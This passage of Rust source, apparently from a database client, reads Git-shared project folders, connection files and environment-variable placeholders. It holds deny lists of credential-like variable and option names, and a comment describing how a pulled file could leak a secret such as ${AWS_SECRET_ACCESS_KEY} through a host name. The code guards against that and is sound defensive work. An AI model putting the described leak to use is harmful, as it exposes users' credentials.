//! Projects: team work through Git.
//!
//! A project is a folder of plain, diff-friendly files that a team keeps in a Git repository (no server):
//!
//! ```text
//! <project>/
//!   tablex-project.toml        name, id, format = 1
//!   connections/<slug>.toml    one per connection, never a secret
//!   queries/**/*.sql           saved SQL, any sub-folders
//!   .gitignore                 holds `.tablex-local/`
//!   .tablex-local/             per user, never committed: `connections/<slug>.toml` overrides fields
//! ```
//!
//! This module is the file side: reading and writing those files, `${NAME}` / `${NAME:-default}` from the
//! environment, the local overrides, the rows a connection file becomes (a [`SavedConnectionRecord`] that is
//! never stored in the connection database), the trust a folder is given, and the remembered list of open
//! projects. A connection's passwords stay in the OS credential store, under the id [`connection_id`] makes of
//! the project, its folder and the slug; agent access is never read from a file (a project connection has no overrides, so
//! it gets the user's default for its type), and the production flag can only make a connection stricter.
//! Git and the UI are the app's.

use crate::records::{
    normalize_uri_scheme, public_connection_uri, public_connection_uri_keeping, redacted_network_settings, validate_uri, ConnectionKind,
};
use engine_storage::connection::SavedConnectionRecord;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use uuid::Uuid;

/// The format this build reads and writes. A folder with a bigger one opens read-only.
pub const FORMAT: u32 = 1;
pub const MANIFEST_FILE: &str = "tablex-project.toml";
pub const CONNECTIONS_DIR: &str = "connections";
pub const QUERIES_DIR: &str = "queries";
pub const SNIPPETS_DIR: &str = "snippets";
/// Per user, never committed.
pub const LOCAL_DIR: &str = ".tablex-local";
/// The first line of a query file that binds it to a connection of the project: `-- tablex: connection=<slug>`.
pub const BINDING_KEY: &str = "connection";
/// No project file is read bigger than this.
const MAX_FILE_BYTES: u64 = 1024 * 1024;
/// A `connections/` folder with more files than this is cut off (each is read again whenever the window comes to
/// the front).
pub const MAX_CONNECTIONS: usize = 500;

pub type Table = toml::Table;

// ---- errors ----------------------------------------------------------------------------------------

/// What went wrong with a project file. `MissingEnv` names the variable, so the UI can say which one to set;
/// `SecretEnv` the one a file may not read (see [`looks_secret_env`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ProjectError {
    Message(String),
    MissingEnv { name: String, file: String },
    SecretEnv { name: String, file: String },
}

impl std::fmt::Display for ProjectError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Message(message) => f.write_str(message),
            Self::MissingEnv { name, file } => write!(
                f,
                "the environment variable {name} is not set (used in {file}); set it, or give it a default with ${{{name}:-value}}"
            ),
            Self::SecretEnv { name, file } => write!(
                f,
                "{file} reads the environment variable {name}, which looks like a secret: a project file may not read it (a pulled file could send it to a server)"
            ),
        }
    }
}

impl std::error::Error for ProjectError {}

impl From<String> for ProjectError {
    fn from(message: String) -> Self {
        Self::Message(message)
    }
}

fn message<T>(text: impl Into<String>) -> Result<T, ProjectError> {
    Err(ProjectError::Message(text.into()))
}

// ---- environment variables -------------------------------------------------------------------------

/// `text` with every `${NAME}` and `${NAME:-default}` replaced from `env`. `Err(name)` is the first variable
/// that `env` does not have and the text gives no default for; a `${` that is not closed or names something
/// else than a variable is `Err` with the offending text.
pub fn interpolate(text: &str, env: &dyn Fn(&str) -> Option<String>) -> Result<String, Interpolation> {
    interpolate_inner(text, env, None)
}

/// [`interpolate`]; with `lenient`, a variable that is missing reads as empty and its name is put there.
fn interpolate_inner(
    text: &str,
    env: &dyn Fn(&str) -> Option<String>,
    lenient: Option<&std::cell::RefCell<Option<String>>>,
) -> Result<String, Interpolation> {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(start) = rest.find("${") {
        out.push_str(&rest[..start]);
        let after = &rest[start + 2..];
        let Some(end) = after.find('}') else {
            return Err(Interpolation::Syntax(rest[start..].to_owned()));
        };
        let body = &after[..end];
        let (name, default) = match body.split_once(":-") {
            Some((name, default)) => (name, Some(default)),
            None => (body, None),
        };
        let valid = !name.is_empty()
            && !name.starts_with(|c: char| c.is_ascii_digit())
            && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
        if !valid {
            return Err(Interpolation::Syntax(format!("${{{body}}}")));
        }
        if looks_secret_env(name) {
            return Err(Interpolation::Secret(name.to_owned()));
        }
        match env(name).filter(|value| !value.is_empty()).or_else(|| default.map(str::to_owned)) {
            Some(value) => out.push_str(&value),
            None => match lenient {
                Some(first) => {
                    first.borrow_mut().get_or_insert_with(|| name.to_owned());
                }
                None => return Err(Interpolation::Missing(name.to_owned())),
            },
        }
        rest = &after[end + 1..];
    }
    out.push_str(rest);
    Ok(out)
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Interpolation {
    Missing(String),
    Syntax(String),
    /// The variable's name looks like a secret's: it is never read.
    Secret(String),
}

/// Whether the environment variable `name` looks like it holds a credential. A file that comes with a `git pull`
/// could put `${AWS_SECRET_ACCESS_KEY}` in a host name and have it sent to a server or a resolver, so such a
/// variable is never expanded, default or not.
pub fn looks_secret_env(name: &str) -> bool {
    let name = name.to_ascii_uppercase();
    name.ends_with("_KEY")
        || [
            "PASSWORD", "PASSWD", "SECRET", "TOKEN", "CREDENTIAL", "PRIVATE", "APIKEY", "API_KEY", "ACCESS_KEY", "SESSION", "COOKIE", "AUTH",
        ]
        .iter()
        .any(|needle| name.contains(needle))
}

/// The process environment.
pub fn process_env(name: &str) -> Option<String> {
    std::env::var(name).ok()
}

fn interpolate_table(
    table: &mut Table,
    env: &dyn Fn(&str) -> Option<String>,
    lenient: Option<&std::cell::RefCell<Option<String>>>,
    file: &str,
) -> Result<(), ProjectError> {
    for (_, value) in table.iter_mut() {
        interpolate_value(value, env, lenient, file)?;
    }
    Ok(())
}

fn interpolate_value(
    value: &mut toml::Value,
    env: &dyn Fn(&str) -> Option<String>,
    lenient: Option<&std::cell::RefCell<Option<String>>>,
    file: &str,
) -> Result<(), ProjectError> {
    match value {
        toml::Value::String(text) if text.contains("${") => {
            *text = interpolate_inner(text, env, lenient).map_err(|error| match error {
                Interpolation::Missing(name) => ProjectError::MissingEnv { name, file: file.to_owned() },
                Interpolation::Syntax(at) => ProjectError::Message(format!("{file}: cannot read {at}")),
                Interpolation::Secret(name) => ProjectError::SecretEnv { name, file: file.to_owned() },
            })?;
        }
        toml::Value::Array(items) => {
            for item in items {
                interpolate_value(item, env, lenient, file)?;
            }
        }
        toml::Value::Table(table) => interpolate_table(table, env, lenient, file)?,
        _ => {}
    }
    Ok(())
}

// ---- ids and names ---------------------------------------------------------------------------------

/// The id of a project connection: the same for the same project, folder and slug on every run, and never the
/// id of a stored connection. The OS credential store keeps the connection's secrets under it. The folder is in
/// it, so a second clone, a copy or a repository that reuses a manifest id never shares ids (nor passwords)
/// with the project it looks like; `root` is the canonical path ([`load`] makes it).
pub fn connection_id(project_id: &str, root: &Path, slug: &str) -> Uuid {
    let mut hash = Sha256::new();
    hash.update(b"tablex-project\0");
    hash.update(project_id.as_bytes());
    hash.update(b"\0");
    hash.update(root.as_os_str().as_encoded_bytes());
    hash.update(b"\0");
    hash.update(slug.as_bytes());
    let digest = hash.finalize();
    let mut bytes = [0u8; 16];
    bytes.copy_from_slice(&digest[..16]);
    bytes[6] = (bytes[6] & 0x0f) | 0x50;
    bytes[8] = (bytes[8] & 0x3f) | 0x80;
    Uuid::from_slice(&bytes).expect("16 bytes")
}

/// A file name for a connection called `name`: lowercase letters, digits and dashes.
pub fn slugify(name: &str) -> String {
    let mut slug = String::new();
    for c in name.trim().chars() {
        if c.is_alphanumeric() && c.is_ascii() {
            slug.push(c.to_ascii_lowercase());
        } else if !slug.ends_with('-') && !slug.is_empty() {
            slug.push('-');
        }
    }
    let slug = slug.trim_matches('-').to_owned();
    if slug.is_empty() {
        "connection".into()
    } else {
        slug
    }
}

/// A slug for `name` that no file of `connections/` has yet (`name`, `name-2`, ...).
pub fn unique_slug(root: &Path, name: &str) -> String {
    let base = slugify(name);
    let mut slug = base.clone();
    let mut n = 2;
    while root.join(CONNECTIONS_DIR).join(format!("{slug}.toml")).exists() {
        slug = format!("{base}-{n}");
        n += 1;
    }
    slug
}

/// The slug a query file binds itself to, from its first line (`-- tablex: connection=<slug>`).
pub fn parse_binding(sql: &str) -> Option<&str> {
    let first = sql.lines().next()?.trim();
    let body = first.strip_prefix("--")?.trim().strip_prefix("tablex:")?.trim();
    let slug = body.strip_prefix(BINDING_KEY)?.trim().strip_prefix('=')?.trim();
    (!slug.is_empty() && !slug.contains(char::is_whitespace)).then_some(slug)
}

/// The first line that binds a query to `slug`.
pub fn binding_line(slug: &str) -> String {
    format!("-- tablex: {BINDING_KEY}={slug}\n")
}

// ---- manifest --------------------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Manifest {
    #[serde(default)]
    pub name: String,
    /// Names the project in the credential store (see [`connection_id`]). A new project writes one; a folder
    /// without one is identified by its path.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub id: Option<String>,
    #[serde(default = "first_format")]
    pub format: u32,
    /// Keys this version does not know: kept when the file is written again.
    #[serde(flatten)]
    pub extra: BTreeMap<String, toml::Value>,
}

fn first_format() -> u32 {
    1
}

// ---- connection files ------------------------------------------------------------------------------

/// A number or a text (a port may be `"${DB_PORT:-5432}"`).
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(untagged)]
pub enum Scalar {
    Int(i64),
    Bool(bool),
    Text(String),
}

impl Scalar {
    fn text(&self) -> String {
        match self {
            Self::Int(n) => n.to_string(),
            Self::Bool(b) => b.to_string(),
            Self::Text(t) => t.clone(),
        }
    }

    fn of(text: &str) -> Self {
        text.parse::<i64>().map_or_else(|_| Self::Text(text.to_owned()), Self::Int)
    }
}

/// The SSH tunnel of a connection: coordinates only (no password, passphrase or key text).
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct SshFile {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub host: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<Scalar>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub user: Option<String>,
    /// `password`, `key`, `agent` or `keyboard-interactive`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub auth_method: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub private_key_path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub config_host: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub remote_host: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub remote_port: Option<Scalar>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub jumps: Vec<JumpFile>,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct JumpFile {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub host: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<Scalar>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub user: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub auth_method: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub private_key_path: Option<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct ProxyFile {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// `socks5` or `http`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub kind: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub host: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<Scalar>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub user: Option<String>,
}

/// One `connections/<slug>.toml`. The field order is the order of the file.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct ConnectionFile {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub name: Option<String>,
    #[serde(default, rename = "type", skip_serializing_if = "Option::is_none")]
    pub kind: Option<String>,
    /// A database that speaks a driver's protocol (`tidb`, `cockroachdb`, ...).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub preset: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub host: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<Scalar>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub database: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub user: Option<String>,
    /// A file database (SQLite, DuckDB): relative to the project folder, or absolute.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub path: Option<String>,
    /// The connection URI without a password, for what host, port and database cannot say (a seed list).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub uri: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub color: Option<String>,
    /// Only ever makes a connection stricter: its type is Production.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub production: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub folder: Option<String>,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub options: BTreeMap<String, Scalar>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ssh: Option<SshFile>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub proxy: Option<ProxyFile>,
    /// Keys this version does not know: kept when the file is written again, and never read (agent access
    /// among them).
    #[serde(flatten)]
    pub extra: BTreeMap<String, toml::Value>,
}

fn text_json(object: &serde_json::Map<String, serde_json::Value>, key: &str) -> Option<String> {
    match object.get(key)? {
        serde_json::Value::String(text) if !text.is_empty() => Some(text.clone()),
        serde_json::Value::Number(number) => Some(number.to_string()),
        _ => None,
    }
}

/// Option names that would carry a credential: a file never has one.
fn looks_secret(key: &str) -> bool {
    let key = key.to_ascii_lowercase();
    ["password", "passwd", "pwd", "secret", "token", "passphrase", "privatekey", "private_key", "apikey", "api_key", "sslkey"]
        .iter()
        .any(|needle| key.contains(needle))
}

const PERCENT: &percent_encoding::AsciiSet = &percent_encoding::NON_ALPHANUMERIC.remove(b'-').remove(b'.').remove(b'_').remove(b'~');

impl ConnectionFile {
    pub fn connection_kind(&self) -> Result<ConnectionKind, ProjectError> {
        let Some(kind) = self.kind.as_deref() else {
            return message("no `type` (postgresql, mysql, sqlite, ...)");
        };
        ConnectionKind::from_persisted(kind)
            .filter(ConnectionKind::is_supported)
            .map_or_else(|| message(format!("the type {kind:?} is not one tablex knows")), Ok)
    }

    /// The URI of the connection, never with a password. `root` is what a relative `path` is relative to.
    fn build_uri(&self, kind: ConnectionKind, root: &Path) -> Result<String, ProjectError> {
        if let Some(uri) = self.uri.as_deref().filter(|uri| !uri.is_empty()) {
            if public_connection_uri(uri)? != uri {
                return message("`uri` has a password or an option that may hold a secret: passwords never go in a project file");
            }
            validate_uri(kind, uri)?;
            return Ok(uri.to_owned());
        }
        let scheme = kind.expected_scheme();
        if kind.is_file_database() {
            let Some(path) = self.path.as_deref().filter(|path| !path.is_empty()) else {
                return message("a file database needs a `path`");
            };
            let absolute = path.starts_with('/') || path.starts_with('\\') || path.as_bytes().get(1) == Some(&b':');
            // A canonical root is `\\?\C:\dir` on Windows: that `?` would start the URI's query for the driver.
            let full = if absolute {
                path.to_owned()
            } else {
                let joined = root.join(path).to_string_lossy().into_owned();
                crate::platform::without_verbatim_prefix(&joined).unwrap_or(joined)
            };
            return Ok(format!("{scheme}://{full}"));
        }
        let Some(host) = self.host.as_deref().filter(|host| !host.is_empty()) else {
            return message("no `host`");
        };
        let mut uri = format!("{scheme}://");
        if let Some(user) = self.user.as_deref().filter(|user| !user.is_empty()) {
            uri.push_str(&percent_encoding::utf8_percent_encode(user, PERCENT).to_string());
            uri.push('@');
        } else if kind == ConnectionKind::Redis {
            // `redis://:@host`: no user, no password.
            uri.push_str(":@");
        }
        if host.contains(':') && !host.starts_with('[') {
            uri.push_str(&format!("[{host}]"));
        } else {
            uri.push_str(host);
        }
        if let Some(port) = &self.port {
            let port = port.text();
            let port = port.trim();
            if !port.is_empty() {
                if port.parse::<u16>().is_err() {
                    return message(format!("the port {port:?} is not a number"));
                }
                uri.push(':');
                uri.push_str(port);
            }
        }
        if let Some(database) = self.database.as_deref().filter(|database| !database.is_empty()) {
            uri.push('/');
            uri.push_str(&percent_encoding::utf8_percent_encode(database, PERCENT).to_string());
        }
        if !self.options.is_empty() {
            let mut query = url::form_urlencoded::Serializer::new(String::new());
            for (key, value) in &self.options {
                if looks_secret(key) {
                    return message(format!("the option {key:?} would carry a secret: passwords never go in a project file"));
                }
                query.append_pair(key, &value.text());
            }
            uri.push('?');
            uri.push_str(&query.finish());
        }
        validate_uri(kind, &uri)?;
        Ok(uri)
    }

    /// The `network_settings_json` the file says, through the allowlist every export uses (a key it does not
    /// know never passes). `trusted` false: the tunnel and the proxy are off, whatever the file says.
    fn build_network_json(&self, trusted: bool) -> Result<String, ProjectError> {
        use serde_json::{json, Map, Value};
        let mut root = Map::new();
        if let Some(ssh) = &self.ssh {
            let mut object = Map::new();
            let mut put = |key: &str, value: Option<String>| {
                if let Some(value) = value {
                    object.insert(key.into(), Value::String(value));
                }
            };
            put("host", ssh.host.clone());
            put("port", ssh.port.as_ref().map(Scalar::text));
            put("user", ssh.user.clone());
            put("authMethod", ssh.auth_method.clone());
            put("privateKeyPath", ssh.private_key_path.clone());
            put("configHost", ssh.config_host.clone());
            put("remoteHost", ssh.remote_host.clone());
            put("remotePort", ssh.remote_port.as_ref().map(Scalar::text));
            object.insert("isEnabled".into(), json!(ssh.enabled.unwrap_or(false)));
            let jumps: Vec<Value> = ssh
                .jumps
                .iter()
                .map(|jump| {
                    let mut item = Map::new();
                    for (key, value) in [
                        ("host", jump.host.clone()),
                        ("port", jump.port.as_ref().map(Scalar::text)),
                        ("user", jump.user.clone()),
                        ("authMethod", jump.auth_method.clone()),
                        ("privateKeyPath", jump.private_key_path.clone()),
                    ] {
                        if let Some(value) = value {
                            item.insert(key.into(), Value::String(value));
                        }
                    }
                    Value::Object(item)
                })
                .collect();
            if !jumps.is_empty() {
                object.insert("jumps".into(), Value::Array(jumps));
            }
            root.insert("ssh".into(), Value::Object(object));
        }
        if let Some(proxy) = &self.proxy {
            let mut object = Map::new();
            for (key, value) in [
                ("host", proxy.host.clone()),
                ("port", proxy.port.as_ref().map(Scalar::text)),
                ("kind", proxy.kind.clone()),
                ("user", proxy.user.clone()),
            ] {
                if let Some(value) = value {
                    object.insert(key.into(), Value::String(value));
                }
            }
            object.insert("isEnabled".into(), json!(proxy.enabled.unwrap_or(false)));
            root.insert("proxy".into(), Value::Object(object));
        }
        let mut safe = redacted_network_settings(&Value::Object(root).to_string(), trusted)?;
        // What the user saves in their own credential store is their choice: the switch is on again.
        if let Some(object) = safe.as_object_mut() {
            for section in object.values_mut().filter_map(Value::as_object_mut) {
                section.insert("saveSecrets".into(), Value::Bool(true));
            }
        }
        let json = safe.to_string();
        let preset = self.preset.as_deref().and_then(crate::preset::by_id);
        Ok(crate::preset::write_into(&json, preset))
    }

    /// Whether the file names an SSH tunnel or a proxy that is switched on.
    pub fn declares_route(&self) -> bool {
        self.ssh.as_ref().is_some_and(|ssh| ssh.enabled == Some(true)) || self.proxy.as_ref().is_some_and(|proxy| proxy.enabled == Some(true))
    }

    /// The file of a connection that is stored in the app: its address and route as the existing export
    /// writes them (no password, no secret-valued option, no secret of a tunnel). Passwords are not in the
    /// record to begin with.
    pub fn from_record(record: &SavedConnectionRecord) -> Result<Self, ProjectError> {
        Self::from_record_with(record, false)
    }

    /// [`Self::from_record`] for an edit of a connection that is in the project already: the options of the host
    /// form are kept unless their names look like a secret's (`connect_timeout`, `application_name`, ...), not only
    /// the allowlist an export keeps, so an edit does not drop what the user added.
    pub fn from_record_for_edit(record: &SavedConnectionRecord) -> Result<Self, ProjectError> {
        Self::from_record_with(record, true)
    }

    fn from_record_with(record: &SavedConnectionRecord, edit: bool) -> Result<Self, ProjectError> {
        let kind = ConnectionKind::from_persisted(&record.db_type)
            .filter(ConnectionKind::is_supported)
            .map_or_else(|| message("the connection's type is not supported"), Ok)?;
        let strict = public_connection_uri(&record.uri)?;
        let public = if edit { public_connection_uri_keeping(&record.uri, |key| !looks_secret(key))? } else { strict.clone() };
        let mut file = Self {
            name: Some(record.name.clone()),
            kind: Some(record.db_type.clone()),
            preset: crate::preset::of_network_json(&record.network_settings_json).map(|preset| preset.id.to_owned()),
            color: Some(record.color_hex.clone()).filter(|color| !color.is_empty()),
            production: (record.connection_type == crate::profile::PRODUCTION).then_some(true),
            ..Self::default()
        };
        let scheme_prefix = format!("{}://", kind.expected_scheme());
        if kind.is_file_database() {
            file.path = public.strip_prefix(&scheme_prefix).map(str::to_owned);
        } else {
            let authority = public.split_once("://").map_or("", |(_, rest)| rest.split(['/', '?', '#']).next().unwrap_or(""));
            let parsed = url::Url::parse(&public).ok();
            match parsed {
                Some(url)
                    if (normalize_uri_scheme(&public).starts_with(&scheme_prefix) || url.scheme() == kind.driver_id())
                        && !authority.contains(',')
                        // A Google address's authority is a project and its path resources in it, not a host and a database.
                        && !kind.signs_in_with_google()
                        && url.host_str().is_some() =>
                {
                    let host = url.host_str().unwrap_or_default().to_owned();
                    file.host = Some(host.trim_start_matches('[').trim_end_matches(']').to_owned());
                    file.port = url.port().map(|port| Scalar::Int(i64::from(port)));
                    let decode = |text: &str| percent_encoding::percent_decode_str(text).decode_utf8_lossy().into_owned();
                    file.user = Some(decode(url.username())).filter(|user| !user.is_empty());
                    file.database = Some(decode(url.path().trim_start_matches('/'))).filter(|database| !database.is_empty());
                    for (key, value) in url.query_pairs() {
                        file.options.insert(key.into_owned(), Scalar::Text(value.into_owned()));
                    }
                }
                // A seed list, `mongodb+srv`, ...: the URI as it is (it has no password: it went through the allowlist,
                // which a `uri` is read back through).
                _ => file.uri = Some(strict),
            }
        }
        let network: serde_json::Value = redacted_network_settings(&record.network_settings_json, true)?;
        if let Some(ssh) = network.get("ssh").and_then(serde_json::Value::as_object) {
            let enabled = ssh.get("isEnabled").and_then(serde_json::Value::as_bool).unwrap_or(false);
            let host = text_json(ssh, "host");
            if enabled || host.is_some() {
                let scalar = |key: &str| text_json(ssh, key).map(|text| Scalar::of(&text));
                let jumps = ssh
                    .get("jumps")
                    .and_then(serde_json::Value::as_array)
                    .map(|jumps| {
                        jumps
                            .iter()
                            .filter_map(serde_json::Value::as_object)
                            .map(|jump| JumpFile {
                                host: text_json(jump, "host"),
                                port: text_json(jump, "port").map(|text| Scalar::of(&text)),
                                user: text_json(jump, "user"),
                                auth_method: text_json(jump, "authMethod"),
                                private_key_path: text_json(jump, "privateKeyPath"),
                            })
                            .collect()
                    })
                    .unwrap_or_default();
                file.ssh = Some(SshFile {
                    enabled: Some(enabled),
                    host,
                    port: scalar("port"),
                    user: text_json(ssh, "user"),
                    auth_method: text_json(ssh, "authMethod"),
                    private_key_path: text_json(ssh, "privateKeyPath"),
                    config_host: text_json(ssh, "configHost"),
                    remote_host: text_json(ssh, "remoteHost"),
                    remote_port: scalar("remotePort"),
                    jumps,
                });
            }
        }
        if let Some(proxy) = network.get("proxy").and_then(serde_json::Value::as_object) {
            let enabled = proxy.get("isEnabled").and_then(serde_json::Value::as_bool).unwrap_or(false);
            let host = text_json(proxy, "host");
            if enabled || host.is_some() {
                file.proxy = Some(ProxyFile {
                    enabled: Some(enabled),
                    kind: text_json(proxy, "kind"),
                    host,
                    port: text_json(proxy, "port").map(|text| Scalar::of(&text)),
                    user: text_json(proxy, "user"),
                });
            }
        }
        Ok(file)
    }

    /// The text of the file.
    pub fn to_toml(&self) -> Result<String, ProjectError> {
        let body = toml::to_string(self).map_err(|error| ProjectError::Message(format!("cannot write the connection: {error}")))?;
        Ok(format!("{CONNECTION_HEADER}{body}"))
    }
}

const CONNECTION_HEADER: &str =
    "# A tablex project connection. No secret goes in this file: the password is kept in the OS credential store.\n# Values may use ${NAME} or ${NAME:-default} (environment variables). `.tablex-local/connections/` overrides fields for one machine.\n";

// ---- the rows a connection file becomes -----------------------------------------------------------

/// A connection of a project, as the app lists and opens it.
#[derive(Debug, Clone)]
pub struct ProjectConnection {
    pub slug: String,
    /// The record the app lists and connects with: it never goes into the connection database.
    pub record: SavedConnectionRecord,
    /// The file or the environment does not allow a connect: said when the user connects.
    pub error: Option<ProjectError>,
    /// The file switches on an SSH tunnel or a proxy (an untrusted project has them off in `record`).
    pub routed: bool,
}

/// One file of `connections/`, merged with this user's local overrides.
#[derive(Debug, Clone)]
pub struct Slot {
    pub slug: String,
    /// The merged table; `Err` is why the file cannot be read.
    pub table: Result<Table, ProjectError>,
    /// The user chose to keep this connection's password in the credential store (a local setting).
    pub save_password: bool,
}

fn deep_merge(base: &mut Table, over: Table) {
    for (key, value) in over {
        match (base.get_mut(&key), value) {
            (Some(toml::Value::Table(base)), toml::Value::Table(over)) => deep_merge(base, over),
            (_, value) => {
                base.insert(key, value);
            }
        }
    }
}

impl Slot {
    /// The connection this file is, for the project `project_id` at `root`. Always a row: a variable that is
    /// not set reads as empty and the error says which, so the connection is listed and the connect explains.
    pub fn connection(
        &self,
        project_id: &str,
        root: &Path,
        trusted: bool,
        env: &dyn Fn(&str) -> Option<String>,
    ) -> ProjectConnection {
        let file_name = format!("{CONNECTIONS_DIR}/{}.toml", self.slug);
        let mut error = None;
                let mut file = ConnectionFile::default();
        match &self.table {
            Err(failure) => error = Some(failure.clone()),
            Ok(table) => {
                let mut table = table.clone();
                let missing = std::cell::RefCell::new(None::<String>);
                if let Err(failure) = interpolate_table(&mut table, env, Some(&missing), &file_name) {
                    error = Some(failure);
                } else if let Some(name) = missing.into_inner() {
                    error = Some(ProjectError::MissingEnv { name, file: file_name.clone() });
                }
                match toml::Value::Table(table).try_into::<ConnectionFile>() {
                    Ok(parsed) => file = parsed,
                    Err(failure) => {
                        error.get_or_insert(ProjectError::Message(format!("{file_name}: {failure}")));
                    }
                }
            }
        }
        let kind = file.connection_kind();
        let uri = kind.clone().and_then(|kind| file.build_uri(kind, root));
        let network = file.build_network_json(trusted);
        let routed = file.declares_route();
        for failure in [kind.clone().err(), uri.clone().err(), network.clone().err()].into_iter().flatten() {
            let failure = match failure {
                ProjectError::Message(text) => ProjectError::Message(format!("{file_name}: {text}")),
                other => other,
            };
            error.get_or_insert(failure);
        }
        let db_type = file.kind.clone().filter(|_| kind.is_ok()).unwrap_or_else(|| "sqlite".into());
        // A row that cannot be used still has a URI the lists can show.
        let uri = uri.unwrap_or_else(|_| format!("{}://{}", ConnectionKind::from_persisted(&db_type).map_or("sqlite", |kind| kind.expected_scheme()), file.host.clone().unwrap_or_else(|| self.slug.clone())));
        let production = file.production == Some(true);
        let record = SavedConnectionRecord {
            id: connection_id(project_id, root, &self.slug).to_string().to_ascii_uppercase(),
            name: file.name.clone().filter(|name| !name.trim().is_empty()).unwrap_or_else(|| self.slug.clone()),
            uri,
            db_type,
            color_hex: file.color.clone().unwrap_or_default(),
            save_password: self.save_password,
            save_proxy_password: false,
            network_settings_json: network.unwrap_or_else(|_| "{}".into()),
            is_pinned: false,
            last_connected: None,
            created_at: 0.0,
            updated_at: 0.0,
            connection_type: if production { crate::profile::PRODUCTION.into() } else { String::new() },
            // Never from the file: a project connection gets the user's default for its type.
            overrides_json: String::new(),
        };
        ProjectConnection { slug: self.slug.clone(), record, error, routed }
    }
}

// ---- reading and writing --------------------------------------------------------------------------

/// A project folder read from disk.
#[derive(Debug, Clone)]
pub struct Project {
    pub root: PathBuf,
    pub manifest: Manifest,
    /// The manifest's id (a folder without one: its path); with the folder and the slug it makes a connection's id.
    pub id: String,
    /// The folder is of a newer format than this build: shown, never written.
    pub read_only: bool,
    /// `connections/` has more files than [`MAX_CONNECTIONS`]: the first ones by name are read, the rest are not.
    pub too_many: bool,
    pub slots: Vec<Slot>,
}

impl Project {
    pub fn name(&self) -> String {
        if self.manifest.name.trim().is_empty() {
            self.root.file_name().map_or_else(|| "project".into(), |name| name.to_string_lossy().into_owned())
        } else {
            self.manifest.name.clone()
        }
    }

    pub fn connections(&self, trusted: bool, env: &dyn Fn(&str) -> Option<String>) -> Vec<ProjectConnection> {
        self.slots.iter().map(|slot| slot.connection(&self.id, &self.root, trusted, env)).collect()
    }

    pub fn slot(&self, slug: &str) -> Option<&Slot> {
        self.slots.iter().find(|slot| slot.slug == slug)
    }
}

fn read_text(path: &Path) -> Result<Option<String>, ProjectError> {
    use std::io::Read as _;
    let file = match std::fs::File::open(path) {
        Ok(file) => file,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(error) => return message(format!("cannot read {}: {error}", path.display())),
    };
    let mut bytes = Vec::new();
    file.take(MAX_FILE_BYTES + 1)
        .read_to_end(&mut bytes)
        .map_err(|error| ProjectError::Message(format!("cannot read {}: {error}", path.display())))?;
    if bytes.len() as u64 > MAX_FILE_BYTES {
        return message(format!("{} is too large", path.display()));
    }
    String::from_utf8(bytes).map(Some).map_err(|_| ProjectError::Message(format!("{} is not UTF-8 text", path.display())))
}

fn read_table(path: &Path) -> Result<Option<Table>, ProjectError> {
    let Some(text) = read_text(path)? else { return Ok(None) };
    text.parse::<Table>()
        .map(Some)
        .map_err(|error| ProjectError::Message(format!("{}: {}", path.file_name().map_or_else(String::new, |name| name.to_string_lossy().into_owned()), error.message())))
}

fn write_atomic(path: &Path, text: &str) -> Result<(), ProjectError> {
    let fail = |error: std::io::Error| ProjectError::Message(format!("cannot write {}: {error}", path.display()));
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).map_err(fail)?;
    }
    let temp = path.with_extension(format!("{}.tmp", Uuid::new_v4().to_simple()));
